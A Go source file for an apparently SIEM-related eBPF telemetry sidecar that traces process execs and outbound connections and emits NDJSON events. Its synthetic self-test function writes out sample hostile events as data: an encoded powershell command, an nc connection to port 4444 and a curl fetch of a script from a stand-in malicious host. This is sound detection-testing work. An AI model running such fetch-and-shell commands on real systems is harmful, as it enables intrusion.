// ExSIEM Linux eBPF telemetry sidecar (OPTIONAL ADD-ON).
//
// A standalone, separately-distributed native helper. The ExSIEM Node.js agent
// (exsiem-ktelemetry.js) spawns this and reads its stdout as the KTEL NDJSON
// contract — one JSON kernel event per line. The agent core stays pure-JS and
// zero-dependency; this add-on is opt-in, off by default, and the agent runs
// fully without it.
//
// It loads a compiled eBPF object (embedded), attaches exec + connect syscall
// tracepoints, drains a BPF ring buffer, enriches ppid/exe from /proc, and emits
// the normalized events. If eBPF can't load (no CAP_BPF, locked-down kernel, or
// — for a sandbox — a container without ring-buffer access), it exits non-zero
// with an honest reason so the agent degrades gracefully to userland polling.
//
// GPLv2.
package main

import (
	"bufio"
	_ "embed"
	"bytes"
	"encoding/binary"
	"encoding/json"
	"flag"
	"fmt"
	"net"
	"os"
	"os/signal"
	"strconv"
	"strings"
	"syscall"
	"time"

	"github.com/cilium/ebpf"
	"github.com/cilium/ebpf/link"
	"github.com/cilium/ebpf/ringbuf"
	"github.com/cilium/ebpf/rlimit"
)

//go:embed bpf/exsiem_ktel.bpf.o
var bpfObject []byte

const version = "0.1.0"

// Mirrors struct ktel_event in bpf/exsiem_ktel.bpf.c (packed, little-endian).
//
//	u32 kind, u32 pid, u32 uid, u32 rport, u32 family, u8 comm[16], u8 arg[256]
type ktelEvent struct {
	Kind   uint32
	Pid    uint32
	Uid    uint32
	Rport  uint32
	Family uint32
	Comm   [16]byte
	Arg    [256]byte
}

const (
	ktelExec    = 1
	ktelConnect = 2
)

// KTEL NDJSON line — matches the contract exsiem-ktelemetry.js consumes.
type ktelLine struct {
	T         string `json:"t"`
	Ts        int64  `json:"ts"`
	Pid       int    `json:"pid,omitempty"`
	Ppid      int    `json:"ppid,omitempty"`
	Comm      string `json:"comm,omitempty"`
	Exe       string `json:"exe,omitempty"`
	Args      string `json:"args,omitempty"`
	User      string `json:"user,omitempty"`
	Process   string `json:"process,omitempty"`
	Raddr     string `json:"raddr,omitempty"`
	Rport     int    `json:"rport,omitempty"`
	Proto     string `json:"proto,omitempty"`
	Direction string `json:"direction,omitempty"`
	Source    string `json:"source,omitempty"`
}

func cstr(b []byte) string {
	if i := bytes.IndexByte(b, 0); i >= 0 {
		b = b[:i]
	}
	return string(b)
}

// Best-effort /proc enrichment: ppid + real exe path + resolved username.
func procPpid(pid uint32) int {
	data, err := os.ReadFile(fmt.Sprintf("/proc/%d/stat", pid))
	if err != nil {
		return 0
	}
	// field 4 is ppid; comm (field 2) is in parens and may contain spaces —
	// split after the last ')'.
	s := string(data)
	if idx := strings.LastIndexByte(s, ')'); idx >= 0 && idx+2 < len(s) {
		fields := strings.Fields(s[idx+2:])
		if len(fields) >= 2 { // state, ppid
			if p, err := strconv.Atoi(fields[1]); err == nil {
				return p
			}
		}
	}
	return 0
}

func procExe(pid uint32) string {
	if p, err := os.Readlink(fmt.Sprintf("/proc/%d/exe", pid)); err == nil {
		return p
	}
	return ""
}

func resolveUser(uid uint32) string {
	// Cheap /etc/passwd scan; avoids cgo. Falls back to the numeric uid.
	data, err := os.ReadFile("/etc/passwd")
	if err == nil {
		want := strconv.FormatUint(uint64(uid), 10)
		for _, line := range strings.Split(string(data), "\n") {
			parts := strings.Split(line, ":")
			if len(parts) >= 3 && parts[2] == want {
				return parts[0]
			}
		}
	}
	return strconv.FormatUint(uint64(uid), 10)
}

func emit(w *bufio.Writer, l ktelLine) {
	l.Ts = time.Now().UnixMilli()
	l.Source = "ebpf"
	b, err := json.Marshal(l)
	if err != nil {
		return
	}
	w.Write(b)
	w.WriteByte('\n')
	w.Flush()
}

func decode(ev ktelEvent) (ktelLine, bool) {
	comm := cstr(ev.Comm[:])
	switch ev.Kind {
	case ktelExec:
		filename := cstr(ev.Arg[:])
		return ktelLine{
			T: "exec", Pid: int(ev.Pid), Ppid: procPpid(ev.Pid),
			Comm: comm, Exe: procExe(ev.Pid), Args: filename,
			User: resolveUser(ev.Uid),
		}, true
	case ktelConnect:
		var ip string
		switch ev.Family {
		case 4:
			ip = net.IP(ev.Arg[0:4]).String()
		case 6:
			ip = net.IP(ev.Arg[0:16]).String()
		}
		if ip == "" || ip == "<nil>" {
			return ktelLine{}, false
		}
		return ktelLine{
			T: "connect", Pid: int(ev.Pid), Comm: comm, Process: comm,
			Raddr: ip, Rport: int(ev.Rport), Proto: "tcp", Direction: "outbound",
			User: resolveUser(ev.Uid),
		}, true
	}
	return ktelLine{}, false
}

// synthetic emits a couple of sample events so the agent-integration pipeline
// can be exercised on hosts where eBPF can't load (no BTF / no CAP_BPF /
// sandbox). Real kernel events use the identical output path.
func synthetic(w *bufio.Writer) {
	fmt.Fprintln(os.Stderr, "[exsiem-ktel] synthetic mode — emitting sample kernel events (no eBPF attach)")
	emit(w, ktelLine{T: "exec", Pid: os.Getpid(), Ppid: os.Getppid(), Comm: "powershell",
		Exe: "/usr/bin/pwsh", Args: "powershell -enc ZQ==", User: resolveUser(uint32(os.Getuid()))})
	emit(w, ktelLine{T: "connect", Pid: os.Getpid(), Comm: "nc", Process: "nc",
		Raddr: "203.0.113.9", Rport: 4444, Proto: "tcp", Direction: "outbound"})
	emit(w, ktelLine{T: "exec", Pid: os.Getpid(), Comm: "curl",
		Exe: "/usr/bin/curl", Args: "curl http://malicious.example/x.sh"})
}

func run() error {
	synth := flag.Bool("synthetic", false, "emit sample events without attaching eBPF (pipeline self-test)")
	probe := flag.Bool("probe", false, "probe eBPF support and exit (0=ok, non-zero=unsupported)")
	showVersion := flag.Bool("version", false, "print version and exit")
	flag.Parse()

	if *showVersion {
		fmt.Printf("exsiem-ktel-ebpf %s\n", version)
		return nil
	}

	w := bufio.NewWriter(os.Stdout)
	defer w.Flush()

	if *synth {
		synthetic(w)
		return nil
	}

	// Remove the memlock rlimit so the verifier can load maps/programs.
	if err := rlimit.RemoveMemlock(); err != nil {
		return fmt.Errorf("remove memlock rlimit: %w (need CAP_SYS_RESOURCE/root)", err)
	}

	spec, err := ebpf.LoadCollectionSpecFromReader(bytes.NewReader(bpfObject))
	if err != nil {
		return fmt.Errorf("load bpf spec: %w", err)
	}
	coll, err := ebpf.NewCollection(spec)
	if err != nil {
		return fmt.Errorf("load bpf into kernel: %w (kernel must support BPF ring buffer >=5.8 and grant CAP_BPF)", err)
	}
	defer coll.Close()

	if *probe {
		fmt.Fprintln(os.Stderr, "[exsiem-ktel] eBPF supported: programs+maps loaded OK")
		return nil
	}

	var links []link.Link
	attach := func(prog, group, tp string) error {
		p := coll.Programs[prog]
		if p == nil {
			return fmt.Errorf("program %q missing from object", prog)
		}
		l, err := link.Tracepoint(group, tp, p, nil)
		if err != nil {
			return fmt.Errorf("attach %s:%s: %w", group, tp, err)
		}
		links = append(links, l)
		return nil
	}
	if err := attach("ktel_exec", "sched", "sched_process_exec"); err != nil {
		return err
	}
	if err := attach("ktel_connect", "sock", "inet_sock_set_state"); err != nil {
		return err
	}
	defer func() {
		for _, l := range links {
			l.Close()
		}
	}()

	rd, err := ringbuf.NewReader(coll.Maps["events"])
	if err != nil {
		return fmt.Errorf("open ringbuf: %w", err)
	}
	defer rd.Close()

	fmt.Fprintln(os.Stderr, "[exsiem-ktel] attached: sched:sched_process_exec, sock:inet_sock_set_state — streaming kernel events")

	sig := make(chan os.Signal, 1)
	signal.Notify(sig, os.Interrupt, syscall.SIGTERM)
	go func() { <-sig; rd.Close() }()

	for {
		rec, err := rd.Read()
		if err != nil {
			if err == ringbuf.ErrClosed {
				return nil
			}
			continue
		}
		var ev ktelEvent
		if len(rec.RawSample) < binary.Size(&ev) {
			continue
		}
		if err := binary.Read(bytes.NewReader(rec.RawSample), binary.LittleEndian, &ev); err != nil {
			continue
		}
		if l, ok := decode(ev); ok {
			emit(w, l)
		}
	}
}

func main() {
	if err := run(); err != nil {
		fmt.Fprintf(os.Stderr, "[exsiem-ktel] FATAL: %v\n", err)
		os.Exit(1)
	}
}
